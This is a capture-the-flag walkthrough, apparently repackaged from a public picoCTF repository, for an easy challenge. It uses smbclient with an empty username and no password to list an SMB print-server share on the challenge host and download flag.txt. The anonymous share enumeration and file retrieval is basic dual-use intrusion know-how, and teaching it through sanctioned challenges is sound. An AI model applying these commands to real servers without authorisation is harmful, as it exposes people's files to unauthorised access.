# Printer Shares

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8EF149592C927C2F`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2026/General_Skills/Printer_Shares.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2026/General_Skills/Printer_Shares.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** easy

## Description

Challenge link: https://learn.cylabacademy.org/library/759

## Concept

Challenge link: https://learn.cylabacademy.org/library/759

## Objective

Reproduce the documented solution for Printer Shares and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Solution
- Solution (command 2)
- Get the flag

## Tools

netcat, file, smbclient

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/759

**Expected:** Level: Easy
Tags: General Skills, picoCTF 2026
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: Janice He

Description:
Oops! Someone accidentally sent an important file to a network printer—can you retrieve it from the print server?
The printer is on 13252.

you can try $ nc -vz chatelaine.cylabacademy.net 13252

Hints:
1. knowing how SMB protocol works would be helpful!
2. smbclient and smbutil are good tools

### exploitation: Solution

We start by listing the available shares (-L) with smbclient: The -N specifies no password and prevents the command from prompting for one. Next, we can connect to the shares share and list the files available. The -U parameter sets an empty username. We have two files including a flag.txt file.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/Printer_Shares]
└─$ smbclient -p 13252 -L chatelaine.cylabacademy.net -N

        Sharename       Type      Comment
        ---------       ----      -------
        shares          Disk      Public Share With Guests
        IPC$            IPC       IPC Service (Samba 4.19.5-Ubuntu)
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to chatelaine.cylabacademy.net failed (Error NT_STATUS_IO_TIMEOUT)
Unable to connect with SMB1 -- no workgroup available
```

### exploitation: Solution (command 2)

We start by listing the available shares (-L) with smbclient: The -N specifies no password and prevents the command from prompting for one. Next, we can connect to the shares share and list the files available. The -U parameter sets an empty username. We have two files including a flag.txt file.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/Printer_Shares]
└─$ smbclient -p 13252 -U '' //chatelaine.cylabacademy.net/shares -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Sep 23 09:02:23 2026
  ..                                  D        0  Wed Sep 23 09:02:23 2026
  dummy.txt                           N     1142  Wed Sep 23 02:59:21 2026
  flag.txt                            N       37  Wed Sep 23 09:02:23 2026

                65536 blocks of size 1024. 58696 blocks available
smb: \>
```

### flag_recovery: Get the flag

Let's download the flag file and view it locally. For additional information, please see the references below.

```bash
smb: \> get flag.txt
getting file \flag.txt of size 37 as flag.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
smb: \> exit

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/Printer_Shares]
└─$ cat flag.txt
academy{}
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2026/General_Skills/Printer_Shares.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2026/General_Skills/Printer_Shares.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
